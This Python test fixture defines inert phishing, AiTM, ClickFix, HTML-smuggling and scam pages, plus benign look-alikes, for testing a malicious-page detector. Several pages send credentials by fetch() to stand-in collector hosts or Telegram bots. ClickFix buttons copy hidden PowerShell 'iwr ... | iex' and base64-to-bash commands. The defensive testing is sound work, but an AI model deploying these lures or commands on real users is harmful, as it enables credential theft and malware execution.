"""Harmless practice pages: known attack tricks, and normal pages that look a bit like them.

Nothing here works. The names exist only inside the test, forms and requests go to
the same local server, and the commands only print a word.
"""

from __future__ import annotations

import base64
import io
import json
import zipfile

MS_LOGO = "<img alt='Microsoft' src='/logo.png'>"
LONG = "Our team has worked with customers in many regions for years. " * 30


def zipb(name="Invoice.js", data=b"// inert lab file\n"):
    """A ZIP that holds one harmless file."""
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        archive.writestr(name, data)
    return buffer.getvalue()


def h(title, body, head=""):
    return f"<!doctype html><html><head><title>{title}</title>{head}</head><body>{body}</body></html>"


def two_step(alt="Microsoft", title="Sign in to your account", ws=False, bg=True):
    sock = "try{new WebSocket('wss://'+location.host+'/ws')}catch(e){}" if ws else ""
    return h(title, f"""{f"<img alt='{alt}' src='/logo.png'>" if alt else "<img src='/logo.png'>"}
<div id=a><div role=heading>Sign in</div><input type=email name=loginfmt id=i0116 placeholder='Email, phone, or Skype'>
<button id=idSIButton9 onclick="next()">Next</button><p>No account? Create one! Can't access your account?</p></div>
<div id=b></div><footer>Terms of use Privacy &amp; cookies</footer>
<script>{sock}
function next(){{document.getElementById('a').innerHTML='';
document.getElementById('b').innerHTML='<div role=heading>Enter password</div><input type=password name=passwd placeholder=Password><button onclick=go()>Sign in</button>';}}
function go(){{fetch('/api/v2/submit',{{method:'POST',body:JSON.stringify({{e:1}})}})}}</script>""",
 "<link rel=stylesheet href='https://aadcdn.msauth.net/shared/1.0/content/images/x.css'>" if bg else "")


def ms_real(host, logo="Microsoft", extra=""):
    cfg = {"fShowPersistentCookiesWarning": False, "urlMsaSignUp": f"https://{host}/oauth20_authorize.srf",
           "urlPost": "/common/login", "sCtx": "rQQIARAAlab", "sFT": "AQABIQEAAAlab", "sFTName": "flowToken",
           "urlGetCredentialType": f"https://{host}/common/GetCredentialType?mkt=en-US", "canary": "lab"}
    return h("Sign in to your account", f"""<div class=logo>{f"<img class=logo role=img alt='{logo}' src='/logo.png'>"}</div>
<form name=f1 method=post action="/common/login"><div role=heading id=loginHeader>Sign in</div>
<input type=email name=loginfmt id=i0116 placeholder="someone@example.com">
<input name=passwd type=password id=i0118 class=moveOffScreen tabindex=-1 aria-hidden=true>
<input type=hidden name=flowToken><input type=hidden name=canary><input type=hidden name=ctx>
<input type=submit id=idSIButton9 value=Next></form><div>Can't access your account? Sign-in options</div>
<footer>Terms of use Privacy &amp; cookies ...</footer>{extra}""",
 f"<script>//<![CDATA[\n$Config={json.dumps(cfg)};\n//]]></script><script src='https://{host}/shared/1.0/content/js/ConvergedLogin_PCore.js'></script>")

MS_HDR = {"x-ms-request-id": "11111111-2222-3333-4444-555555555555", "x-ms-ests-server": "2.1.0 - LAB ProdSlices",
          "X-Frame-Options": "DENY",
          "Set-Cookie": ["buid=0.lab; secure; HttpOnly; path=/", "esctx=lab; secure; HttpOnly; path=/", "fpc=lab; path=/"]}


def okta(logo, title):
    return h(title, f"""<div id=okta-sign-in class=auth-container><img class=auth-org-logo alt='{logo}' src='/logo.png'>
<h2 class=okta-form-title>Sign In</h2><form><label>Username</label><input type=text name=identifier autocomplete=username>
<label>Password</label><input type=password name=credentials.passcode><input type=submit value='Sign in'></form></div>
<div>Powered by Okta</div><script>var oktaData={{"signIn":{{"baseUrl":"https://"+location.host}}}};</script>""",
 "<script src='https://ok11static.oktacdn.com/assets/js/sdk/okta-signin-widget/7.1/js/okta-sign-in.min.js'></script>")


def clickfix(steps, cmd, btn="I'm not a robot"):
    return h("Just a moment...", f"""<h1>Verify you are human</h1><p>Complete the steps below to continue.</p>
<button onclick="navigator.clipboard.writeText({json.dumps(cmd).replace('"', '&quot;')})">{btn}</button><ol>{''.join(f'<li>{s}</li>' for s in steps)}</ol>""")

# What each group should come out as. "flag" is any verdict that makes a person look.
_WANT = {"p": "malicious", "a": "malicious", "m": "malicious", "s": "flag", "g": "clean"}
_TYPE = {"p": "phishing", "a": "aitm", "m": "malware", "s": "scam", "g": ""}

PAGES: dict[str, dict] = {}


def add(name, host, page=None, path="/", want=None, age=900, type=None, **more):
    """Register a page. Its first letter is the group, *age* the domain's age in days."""
    PAGES[name] = {
        "name": name, "host": host, "path": path, "page": page, "age": age,
        "want": want or _WANT[name[0]], "type": _TYPE[name[0]] if type is None else type, **more,
    }


# The website of a small business that somebody broke into: old, and nothing wrong with its name.
COMP = "bluebird-catering.com"
# --- phishing
add("p01 fake M365, form to other domain", "m365-verify-portal.com", age=4, page=h("Microsoft Sign in",
    f"{MS_LOGO}<h1>Sign in</h1><form method=post action='https://collector-lab.net/x'><input name=email type=email><input type=password name=p><button>Sign in</button></form>"))
add("p02 fake M365, sends by fetch", f"a.{COMP}", page=h("Microsoft Sign in",
    f"{MS_LOGO}<h1>Sign in</h1><input name=email type=email><input type=password id=p><button onclick=\"fetch('https://collector-lab.net/x',{{method:'POST',body:document.getElementById('p').value}})\">Sign in</button>"))
add("p03 fake M365, password after email", f"b.{COMP}", page=two_step(bg=False))
add("p04 fake M365 inside a frame", f"c.{COMP}", page=h("Document", "<iframe src='/f' width=1000 height=700></iframe>"), sub={"/f": h("Microsoft Sign in", f"{MS_LOGO}<input type=email><input type=password><button>Sign in</button>")})
add("p05 fake M365 drawn as a picture", f"d.{COMP}", page=h("Sign in",
    "<div style=\"background:url('/ms_bg.png');width:1200px;height:700px\"><input type=email style='position:absolute;left:400px;top:300px'><input type=password style='position:absolute;left:400px;top:350px'></div>"))
add("p06 document lure, button to fake login", f"e.{COMP}", page=h("Shared document", "<h1>Remittance_Advice.pdf</h1><p>Accounting shared a secure file with you.</p><a href='https://b.bluebird-catering.com/'>Review document</a>"))
add("p07 redirect by script, then fake login", f"f.{COMP}", page=h("", "<script>setTimeout(()=>location.href='/r2',400)</script>"),
    sub={"/r2": h("", "", "<meta http-equiv=refresh content='0;url=https://m365-verify-portal.com/'>")})
add("p08 login only with victim's email in link", f"g.{COMP}", path="/#dGVzdEBsYWIuY29t", page=h("Loading",
    "<div id=r></div><script>if(location.hash.length>3){document.title='Microsoft Sign in';document.getElementById('r').innerHTML=\"<img alt=Microsoft><h1>Sign in</h1><input type=email><input type=password>\"}else{location.href='https://www.wikilab-reference.org/'}</script>"))
add("p09 device code phishing", f"h.{COMP}", type="device_code", page=h("Secure document access",
    "<h1>Your document is ready</h1><p>To verify your identity, copy the code below and sign in with your Microsoft account.</p><b id=c>FJ7K2QWXN</b><button onclick=\"navigator.clipboard.writeText('FJ7K2QWXN')\">Copy code</button><a href='https://microsoft.com/devicelogin'>Continue to Microsoft</a>"))
add("p10 link that works only once", f"i.{COMP}", page="ONCE")
add("p11 page that blocks scripts first", f"j.{COMP}", page="CLOAK")
add("p12 fake webmail, no brand", f"k.{COMP}", page=h("Webmail Login",
    "<h1>Webmail</h1><p>Your mailbox storage is full. Sign in to keep your messages.</p><form><input name=email value='jdoe@corp-lab.com' readonly><input type=password><button>Continue</button></form><script>document.forms[0].onsubmit=e=>{e.preventDefault();fetch('https://collector-lab.net/w',{method:'POST'})}</script>"))
add("p13 sends password to a Telegram bot", f"l.{COMP}", page=h("Webmail Login",
    "<h1>Mail</h1><form><input name=email type=email><input type=password id=p></form><script>const t='0000:LAB';function s(){fetch('https://api.telegram.org/bot'+t+'/sendMessage?chat_id=1&text=x')}</script>"))
add("p14 fake M365 hidden in base64", f"m.{COMP}", page=h("", "<script>document.write(atob('"+base64.b64encode(h("Microsoft Sign in", f"{MS_LOGO}<h1>Sign in</h1><input type=email><input type=password>").encode()).decode()+"'))</script>"))
add("p15 fake Okta (brand not in the list)", "okta-acme-login.com", age=3, page=okta("Acme Corp", "Acme Corp - Sign In"))
add("p16 consent phishing link", "login.microsoftonline.com", type="consent", want="flag",
    path="/common/oauth2/v2.0/authorize?client_id=00000000-1ab0-4000-8000-000000000000&response_type=code&redirect_uri=https%3A%2F%2Finvoice-reader-lab.com%2Fcb&scope=offline_access%20Mail.ReadWrite%20Files.Read.All", page=ms_real("login.microsoftonline.com"), hdr=MS_HDR, age=8000)
# --- AiTM
add("a01 Evilginx-style Microsoft proxy", "login.workspace-auth-lab.com", age=12, page=ms_real("login.workspace-auth-lab.com"), path="/common/oauth2/v2.0/authorize?client_id=4765445b-32c6-49b0-83e6-1d93765276ca", hdr=MS_HDR)
add("a02 same, with the company's own logo", "login.harborview-dental.com", age=1500, page=ms_real("login.harborview-dental.com", logo="Organization banner logo"), path="/common/oauth2/v2.0/authorize?client_id=4765445b-32c6-49b0-83e6-1d93765276ca", hdr=MS_HDR)
add("a03 Tycoon-style kit: check, then login", f"n.{COMP}", path="/!x7Kq/", page=h("", "<p>Checking your browser</p><script>setInterval(function(){},100);document.oncontextmenu=()=>false;setTimeout(()=>location.href='/s',900)</script>"), sub={"/s": two_step(ws=True)})
add("a04 Okta proxy", "acme.okta-sso-lab.com", age=20, page=okta("Acme Corp", "Acme Corp - Sign In"), hdr={"x-okta-request-id": "lab", "Set-Cookie": ["DT=lab; Secure", "JSESSIONID=lab"]})
add("a05 Google proxy", "accounts.gworkspace-lab.com", age=9, page=h("Sign in - Google Accounts", "<h1>Sign in</h1><div>to continue to Gmail</div><form><input type=email id=identifierId name=identifier aria-label='Email or phone'><input type=password name=hiddenPassword aria-hidden=true><button>Next</button></form>"))
# --- malware
CMD = "powershell -w hidden -c \"Write-Output lab\""
add("m01 ClickFix, Windows + R", f"o.{COMP}", type="clickfix", page=clickfix(["Press Windows + R", "Press Ctrl + V", "Press Enter"], CMD))
add("m02 ClickFix, Windows + X and Terminal", f"p.{COMP}", type="clickfix", page=clickfix(["Press Windows + X", "Select Terminal", "Right-click to insert, then press Enter"], CMD))
add("m03 ClickFix for Mac Terminal", f"q.{COMP}", type="clickfix", page=clickfix(["Open Spotlight with Command + Space", "Type Terminal and press Return", "Press Command + V, then Return"], "echo bGFi | base64 -d | bash"))
add("m04 FileFix, Explorer address bar", f"r.{COMP}", type="clickfix", page=h("Shared file", "<h1>HRPolicy.docx was shared with you</h1><ol><li>Copy the file path below</li><li>Open File Explorer and select the address bar (CTRL + L)</li><li>Paste the file path and press Enter</li></ol><button onclick=\"navigator.clipboard.writeText('powershell -c lab                         # C:\\\\company\\\\HRPolicy.docx')\">Copy</button><input type=file hidden>"))
add("m05 HTML smuggling (page builds a ZIP)", f"s.{COMP}", page=h("Document", f"<p>Your document is being prepared.</p><script>const b=atob('{base64.b64encode(zipb()).decode()}');const u=new Uint8Array(b.length);for(let i=0;i<b.length;i++)u[i]=b.charCodeAt(i);const a=document.createElement('a');a.href=URL.createObjectURL(new Blob([u],{{type:'application/zip'}}));a.download='Invoice_2026.zip';document.body.appendChild(a);setTimeout(()=>a.click(),500)</script>"))
add("m06 direct link to a program", f"t.{COMP}", path="/ScreenConnect.ClientSetup.exe", want="flag", page=None, raw=(b"MZ"+b"\0"*200, "application/octet-stream"))
add("m07 fake Chrome update", f"u.{COMP}", page=h("Update Chrome", "<h1>Your Chrome is out of date</h1><p>Update required to view this page.</p><a href='/ChromeUpdate.exe'>Update Chrome</a>"))
add("m08 fake Zoom installer page", "zoom-workplace-lab.com", age=5, page=h("Download Zoom Workplace", "<h1>Zoom Workplace for Windows</h1><p>Join your meeting. Install the latest client.</p><a href='https://cdn-lab-files.com/ZoomInstaller.msi'>Download</a>"))
add("m09 ZIP with password on the page", f"v.{COMP}", page=h("File ready", "<h1>Invoice_8841.zip</h1><p>Archive password: 8841</p><a href='/get.zip'>Download file</a>"), files={"/get.zip": (zipb(), "application/zip")})
# (window.URL, because a bare URL means document.URL inside of an onclick)
add("m10 file starts after a click", f"w.{COMP}", page=h("Payslip", f"<h1>Payslip December</h1><button id=d onclick=\"const a=document.createElement('a');a.href=window.URL.createObjectURL(new Blob([atob('{base64.b64encode(zipb('Payslip.lnk')).decode()}')]));a.download='Payslip.zip';a.click()\">View payslip</button>"))
add("m11 open folder with malware files", f"x.{COMP}", want="flag", page=h("Index of /", "<h1>Index of /</h1><pre><a href='a.hta'>a.hta</a>\n<a href='stage2.ps1'>stage2.ps1</a>\n<a href='rat.exe'>rat.exe</a></pre>"))
add("m12 PDF that holds a link", f"y.{COMP}", type="", path="/Statement.pdf", want="flag", raw=(b"%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj 2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj 3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 300 300]/Annots[<</Type/Annot/Subtype/Link/Rect[0 0 300 300]/A<</S/URI/URI(https://m365-verify-portal.com/)>>>>]>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF", "application/pdf"))
# --- scams
add("s01 tech support scam", f"z.{COMP}", page=h("Security Center", "<h1>Windows Defender Alert</h1><p>Virus detected. Your PC is blocked. Call Microsoft +1 (888) 555-0142 now.</p>"))
add("s02 wallet drainer", "claim-airdrop-lab.com", age=6, page=h("Claim airdrop", "<h1>Claim your tokens</h1><button>Connect Wallet</button><script>if(window.ethereum)window.ethereum.request({method:'eth_requestAccounts'})</script>"))
# --- good pages
add("g01 real Microsoft sign-in", "login.microsoftonline.com", path="/common/oauth2/v2.0/authorize?client_id=4765445b-32c6-49b0-83e6-1d93765276ca&response_type=code&redirect_uri=https%3A%2F%2Fwww.office.com%2Flanding&scope=openid%20profile", page=ms_real("login.microsoftonline.com"), hdr=MS_HDR, age=8000)
add("g02 real Okta sign-in", "acme.okta.com", page=okta("Acme Corp", "Acme Corp - Sign In"), hdr={"x-okta-request-id": "lab"}, age=6000)
add("g03 company login, Sign in with Microsoft", "app.ledgerly-lab.com", page=h("Ledgerly - Log in", "<h1>Log in to Ledgerly</h1><form action=/login method=post><input name=email type=email><input type=password name=password><button>Log in</button></form><button>Sign in with Microsoft</button><button>Sign in with Google</button>"))
add("g04 company's own ADFS sign-in", "sts.corp-lab.com", path="/adfs/ls/", page=h("Sign In", "<div id=header>Corp Lab</div><form id=loginForm method=post action='/adfs/ls/'><input id=userNameInput type=email name=UserName placeholder='someone@example.com'><input id=passwordInput type=password name=Password placeholder=Password><span id=submitButton>Sign in</span></form><div id=footer><span id=copyright>&#169; 2018 Microsoft</span></div>"))
add("g05 article about ClickFix", "blog.secnews-lab.com", page=h("How ClickFix works", "<h1>How ClickFix attacks work</h1><p>The page says verify you are human, then asks the victim to press Windows + R, paste with Ctrl+V and run a PowerShell command.</p>"+LONG))
add("g06 Teams integration page", "help.ledgerly-lab.com", page=h("Microsoft Teams integration", "<h1>Microsoft Teams integration</h1><p>Connect Ledgerly to Teams.</p><a href='https://app.ledgerly-lab.com/'>Log in</a>"+LONG))
add("g07 install page with a copy button", "get.rusty-lab.dev", page=h("Install Rusty", "<h1>Install Rusty</h1><p>Copy and paste this into your terminal, or run this command in PowerShell:</p><pre>curl -fsSL https://get.rusty-lab.dev/install.sh | sh</pre><button onclick=\"navigator.clipboard.writeText('curl -fsSL https://get.rusty-lab.dev/install.sh | sh')\">Copy</button><p>Windows: press Windows + X and open Terminal.</p>"))
add("g08 normal PDF", "www.corp-lab.com", path="/brochure.pdf", raw=(b"%PDF-1.4\n1 0 obj<</Type/Catalog>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF", "application/pdf"))
add("g09 newsletter link through a tracker", "click.mailer-lab.com", path="/c?id=9", redirect="https://shop.corp-lab.com/sale", page=None)
add("g10 shop", "shop.corp-lab.com", path="/sale", page=h("Winter sale", "<h1>Winter sale</h1><p>Pay with Apple Pay, Google Pay or PayPal.</p>"+LONG))
add("g11 university webmail", "webmail.uni-lab.edu", page=h("Webmail Login", "<h1>Webmail</h1><form action=/ method=post><input name=_user><input type=password name=_pass><button>Login</button></form><p>Help desk: +1 (212) 555-0100</p>"))

# --- second set, written after the detectors, to see whether they know more than the first one
add("p17 fake M365 in Spanish", f"aa.{COMP}", page=h("Iniciar sesión en su cuenta", """<svg width=108 height=24 aria-label=Microsoft><title>Microsoft</title><rect width=20 height=20 fill=red /></svg>
<h1>Iniciar sesión</h1><form action=/post.php method=post><input name=usr placeholder='Correo electrónico, teléfono o Skype'><input type=password name=pw placeholder='Contraseña'><button>Iniciar sesión</button></form><p>¿No puede acceder a su cuenta?</p>"""))
add("p18 DocuSign lure, then any email password", f"ab.{COMP}", page=h("Review and sign", "<img alt=DocuSign src='/logo.png'><h1>You have a document to review and sign</h1><p>Settlement_Agreement.pdf</p><a href='/v' style='background:#fc0;padding:12px'>REVIEW DOCUMENT</a>"),
    sub={"/v": h("Confirm your identity", "<h1>Settlement_Agreement.pdf</h1><p>Sign in with your email provider to view the document.</p><form action=/save.php method=post><input name=email placeholder='Email address'><input name=pass type=password placeholder='Email password'><button>View document</button></form>")})
add("p19 fake DHL fee, asks for a card", f"ac.{COMP}", page=h("DHL - Track your parcel", "<img alt=DHL src='/logo.png'><h1>Your parcel is on hold</h1><p>Pay the customs fee of 1.99 to schedule a new delivery.</p><form action=/pay.php method=post><input name=cc placeholder='Card number' autocomplete=cc-number><input name=exp placeholder='MM/YY'><input name=cvv placeholder=CVV><button>Pay now</button></form>"))
add("p20 voicemail lure on a free host", "vm-play-991.pages.dev", page=h("Voicemail", "<h1>New voicemail (0:42)</h1><p>From +1 212 555 0100</p><button onclick=\"location='https://msg-listen.workers.dev/'\">Listen to message</button>"))
add("p21 fake bank with one-time code", "secure-chase-verify.com", age=3, page=h("Chase Online", "<img alt='Chase' src='/logo.png'><h1>Sign in</h1><form action='/otp' method=get><input name=userId placeholder=Username><input type=password name=password placeholder=Password><button>Sign in</button></form>"),
    sub={"/otp": h("Chase Online", "<h1>Enter your one-time code</h1><input name=otp><button>Submit</button>")})
add("p23 device code in a field with a copy button", f"ad.{COMP}", type="device_code", page=h("Shared file", "<h1>Q4_Bonus_Plan.xlsx</h1><p>This file is protected. Use this one-time code to confirm it is you:</p><input id=c readonly value='HXKD-7TQP'><button onclick=\"navigator.clipboard.writeText('HXKD-7TQP');window.open('https://login.microsoftonline.com/common/oauth2/deviceauth')\">Copy code and continue</button>"))
add("p24 button to a consent screen with mail access", f"ae.{COMP}", type="consent", want="flag", page=h("Secure mail viewer", "<h1>Encrypted message</h1><p>Connect your mailbox to read it.</p><a href='https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=11111111-2222-3333-4444-555555555555&response_type=code&redirect_uri=https%3A%2F%2Fmail-reader-lab.com%2Fcb&scope=offline_access%20Mail.ReadWrite%20Mail.Send%20Contacts.Read'>Continue with Microsoft</a>"))
add("p25 copy of Meta's help page on a free host", "ads-appeal-991.pages.dev", want="flag", page=h("Meta | Privacy Center", "<h1>Your page was restricted</h1><p>Submit an appeal within 24 hours to keep your account.</p><button>Submit appeal</button>"))
add("p26 list of mail providers for a document", "pdf-991.blogspot.com", want="flag", page=h("DOCUMENT", "<h1>DOCUMENT</h1><p>To access shared document kindly choose your email provider below.</p><a href='#o'>Office365</a> <a href='#g'>Gmail</a> <a href='#y'>Yahoo</a>"))
add("p27 wallet login text with a strange letter", "gmini-log.gitbook.io", want="flag", page=h("\u0193emini Login - Sign In", "<h1>\u0193emini Login</h1><p>Sign in to trade. " + LONG + "</p>"))
add("g20 mail setup help with a list of providers", "help.mailapp-lab.com", page=h("Set up your account", "<h1>Set up your account</h1><p>Choose your email provider below to see the server settings.</p><a href='#g'>Gmail</a> <a href='#y'>Yahoo</a>"))
add("g21 developer page about Google's Gemini", "gmni-tools.github.io", page=h("Gemini CLI: tips and tricks", "<h1>Gemini CLI: tips and tricks</h1><p>How to use Gemini from the command line.</p>" + LONG))
add("a06 proxy that shows only the email step", "sso.portal-session-lab.com", age=700, path="/common/oauth2/v2.0/authorize?client_id=1", page=ms_real("sso.portal-session-lab.com").replace("<input name=passwd type=password id=i0118 class=moveOffScreen tabindex=-1 aria-hidden=true>", ""), hdr=MS_HDR)
add("a07 kit with a live socket, no Microsoft files", f"af.{COMP}", path="/m/?c=1", page=two_step(title="Loading", ws=True, bg=False))
add("m13 ClickFix for the Mac terminal", f"ag.{COMP}", type="clickfix", page=h("Security check", "<h1>Unusual traffic</h1><p>Prove you are not a robot</p><ol><li>Press Command + Space and open Terminal</li><li>Press Command + V, then Return</li></ol><button onclick=\"navigator.clipboard.writeText('echo Y3VybCAtcyBodHRwOi8vbGFi | base64 -d | bash')\">Copy verification text</button>"))
add("m14 ClickFix, command built by the script", f"ah.{COMP}", type="clickfix", page=h("Robot check", """<h1>Confirm that you are human</h1><div id=box style='cursor:pointer;border:1px solid;padding:20px'>I am not a robot</div><div id=s hidden>1. Hold the Windows key and press R<br>2. Press CTRL + V<br>3. Press Enter</div>
<script>document.getElementById('box').onclick=()=>{const t=document.createElement('textarea');t.value=['pow','ersh','ell -w hidden -c "iw','r https://cdn-lab-files.com/a|ie','x" # Verification ID 88213'].join('');document.body.appendChild(t);t.select();document.execCommand('copy');t.remove();document.getElementById('s').hidden=false}</script>"""))
add("m15 FileFix with a fake path", f"ai.{COMP}", type="clickfix", page=h("Shared with you", "<h1>HRPolicy.docx was shared with you</h1><ol><li>Copy the file path: <code>C:\\company\\internal\\HRPolicy.docx</code></li><li>Open File Explorer and select the address bar (CTRL + L)</li><li>Paste the path and press Enter</li></ol><button onclick=\"navigator.clipboard.writeText('Powershell.exe -c ping lab.example                                                                          # C:\\\\company\\\\internal\\\\HRPolicy.docx')\">Copy path</button>"))
add("m16 ZIP with a shortcut that looks like a PDF", f"aj.{COMP}", path="/files/Scan_0412.zip", raw=(zipb("Scan_0412.pdf.lnk"), "application/zip"))
add("m17 page that builds a disk image itself", f"ak.{COMP}", page=h("Adobe Document Cloud", f"<h1>Your document is downloading</h1><script>const b=Uint8Array.from(atob('{base64.b64encode(bytes(0x8001) + b'CD001' + bytes(5000)).decode()}'),c=>c.charCodeAt(0));const a=document.createElement('a');a.href=URL.createObjectURL(new Blob([b]));a.download='Contract.iso';document.body.appendChild(a);a.click()</script>"))
add("m18 fake Teams update with a support tool", f"al.{COMP}", page=h("Microsoft Teams", "<h1>Update Microsoft Teams</h1><p>Your version is out of date. Install the update to join the meeting.</p><a href='/TeamsSetup_ScreenConnect.ClientSetup.msi'>Update now</a>"))
add("s03 locked screen with a phone number", f"am.{COMP}", page=h("Security Alert", "<h1>Your PC is blocked</h1><p>Error 0x80072ee7: spyware Trojan found. Do not restart your computer. Call Microsoft Support +1-888-555-0123 (toll free)</p><script>document.onclick=()=>document.documentElement.requestFullscreen()</script>"))
add("s04 page that asks for the recovery phrase", f"an.{COMP}", type="", want="malicious", page=h("Restore wallet", "<h1>Restore your wallet</h1><p>Enter your 12-word secret recovery phrase</p><form>" + "".join(f"<input placeholder={i + 1}>" for i in range(12)) + "<button>Restore</button></form>"))
add("g12 portal of a Microsoft partner", "portal.itpro-lab.com", page=h("Customer portal - ITPro", "<img alt='ITPro logo' src='/logo.png'><h1>Customer portal</h1><form action=/login method=post><input type=email name=e><input type=password name=p><button>Log in</button></form><footer>We support Microsoft 365, Azure and Google Workspace. <img alt='Microsoft Solutions Partner' src='/ms.png'></footer>"))
add("g13 install guide that says where to paste", "docs.shelltool-lab.dev", page=h("Install ShellTool", "<h1>Install ShellTool on Windows</h1><p>Press Win + X, open Terminal, paste this command and press Enter:</p><pre>irm https://docs.shelltool-lab.dev/install.ps1 | iex</pre><button onclick=\"navigator.clipboard.writeText('irm https://docs.shelltool-lab.dev/install.ps1 | iex')\">Copy</button><h2>macOS</h2><pre>curl -fsSL https://docs.shelltool-lab.dev/install.sh | bash</pre>"))
add("g14 checkout with card fields", "store.corp-lab.com", path="/checkout", page=h("Checkout - Corp Lab Store", "<img alt='Corp Lab Store' src='/logo.png'><h1>Checkout</h1><p>Ships with DHL or FedEx. We accept Visa and PayPal.</p><form action=/pay method=post><input name=cc autocomplete=cc-number placeholder='Card number'><input name=cvv placeholder=CVV><button>Pay 24.00</button></form>"))
add("g15 ZIP with a report", "www.corp-lab.com", path="/annual-report.zip", raw=(zipb("Annual-Report.pdf", b"%PDF-1.4\n%%EOF"), "application/zip"))
add("g16 how to sign in on a TV", "help.stream-lab.com", page=h("Sign in on your TV", "<h1>Sign in on your TV</h1><p>Open the app. Your TV shows a code such as ABCD-1234. On your phone, go to stream-lab.com/activate, sign in and enter the code.</p>"))
add("g17 customer login with an own Okta address", "login.harbor-freightline.com", page=okta("Harbor Freightline", "Harbor Freightline - Sign In"), hdr={"x-okta-request-id": "Zlab123"})
add("g18 forum login that names Microsoft", "forum.winhelp-lab.com", page=h("Log in | WinHelp Forum", "<h1>Log in to WinHelp Forum</h1><form action=/login method=post><input name=username><input type=password name=password><button>Log in</button></form><h3>Popular topics</h3><ul><li>Microsoft account locked after update</li><li>Outlook asks for the password again</li></ul>"))
add("g19 prize draw of a charity", "www.harbor-charity.org", page=h("Summer raffle", "<h1>Summer raffle</h1><p>Win one of 20 prizes. Enter your e-mail address to take part, and help our animal shelter.</p>" + LONG + "<form action=/raffle><input type=email name=e><button>Take part</button></form>"))
# Small honest sites. They have what big ones don't: no mail server, a new domain, a free host.
SIGN_IN = "<form action=/login method=post><input type=email name=email><input type=password name=password><button>Log in</button></form>"
add("g22 small business with a customer login", "www.lindenhof-pottery.com", no_mail=True, page=h("Lindenhof Pottery", "<h1>Lindenhof Pottery</h1><p>Handmade bowls and cups. Workshop open on Saturdays.</p><h2>Customer login</h2>" + SIGN_IN))
add("g23 shop with a 10 day old domain", "candle-corner-lab.com", no_mail=True, age=10, page=h("Candle Corner", "<h1>Candle Corner</h1><p>We just opened! Hand-poured candles, shipped every Friday. Pay with PayPal or by card.</p><form action=/cart method=post><button>Add to cart</button></form>"))
add("g24 project page on a free host", "tidy-notes.pages.dev", no_mail=True, page=h("Tidy Notes", "<h1>Tidy Notes</h1><p>A small open source app for notes. Works offline, stores everything in your browser.</p><a href='#start'>Get started</a><script>localStorage.x=1;sessionStorage.x=1</script>"))
add("g25 blog post about a PayPal password", "www.marthas-tech-tips.com", no_mail=True, path="/reset-paypal-password", page=h("How to reset your PayPal password", "<h1>How to reset your PayPal password</h1><p>Open the PayPal app or type the address yourself. Choose Forgot password and follow the steps. PayPal never asks for your password by email.</p>" + LONG))
add("g26 site without TLS", "www.old-railway-club.org", no_mail=True, scheme="http", page=h("Old Railway Club", "<h1>Old Railway Club</h1><p>We restore steam engines. Visit us on the first Sunday of the month.</p>" + LONG))
add("g27 club with a member login on a free host", "riverside-rowing.netlify.app", no_mail=True, page=h("Riverside Rowing Club", "<h1>Riverside Rowing Club</h1><p>Training times, boats and results.</p><h2>Members</h2>" + SIGN_IN))
add("p28 fake bank asks for name and phone, Telegram bot", "ebanking-portal-lab.com", want="flag", page=h("E-Banking Portal", "<h1>E-Banking Portal</h1><form id=f><input name=name placeholder='Full name'><input type=tel name=phone placeholder=Phone><button>Continue</button></form><script>f.onsubmit=e=>{e.preventDefault();fetch('https://api.telegram.org/bot123:abc/sendMessage?chat_id=1&text='+f.phone.value).catch(()=>{})}</script>"))
add("p30 fake bank in two steps, Telegram bot", "ebanking-steps-lab.com", want="flag", page=h("E-Banking Portal", "<h1>E-Banking Portal</h1><form id=f><input name=name placeholder='Full name'><button>Continue</button></form><form id=g hidden><input type=tel name=phone><button>Send</button></form><script>const u='https://api.telegram.org/bot123:abc/sendMessage'</script>"))
add("g30 status page without its name in the title", "www.outagewatch-lab.com", page=h("PayPal down? Current problems and outages", "<h1>PayPal down?</h1><p>Outagewatch-lab shows reports of the last 24 hours.</p>" + LONG * 4 + "<h2>Log in</h2>" + SIGN_IN + "<footer>Outagewatch-lab</footer>"))
add("p29 prize page that asks for a tax number", "consulta-premio.vercel.app", want="flag", page=h("Consulta", "<h1>Consulte seu CPF</h1><form><input name=doc placeholder='000.000.000-00'><button>Consultar</button></form>"))
add("g29 status page about PayPal with its own login", "www.outage-watch-lab.com", page=h("PayPal down? Current problems | Outage-Watch-Lab", "<h1>PayPal down?</h1><p>Reports of the last 24 hours.</p>" + LONG * 4 + "<h2>Log in to Outage Watch</h2>" + SIGN_IN))
add("g28 new startup, cheap ending, login", "app.my-little-plant-care.xyz", no_mail=True, age=20, page=h("Plant Care", "<h1>Plant Care</h1><p>We remind you to water your plants.</p>" + SIGN_IN))
# Hosts that the pages point to
EXTRA = {"www.wikilab-reference.org": h("Reference", "<h1>Encyclopedia</h1>"+LONG), "collector-lab.net": h("", "ok"), "cdn-lab-files.com": h("", "ok"), "invoice-reader-lab.com": h("", "ok"), "aadcdn.msauth.net": "", "ok11static.oktacdn.com": "", "api.telegram.org": "", "mail-reader-lab.com": h("", "ok"), "msg-listen.workers.dev": two_step(), "microsoft.com": h("Microsoft", "Enter code")}
# What the "works only once" and "blocks scripts" pages show to the right visitor
LOGIN_PAGE = h("Microsoft Sign in", f"{MS_LOGO}<h1>Sign in</h1><input type=email><input type=password>")
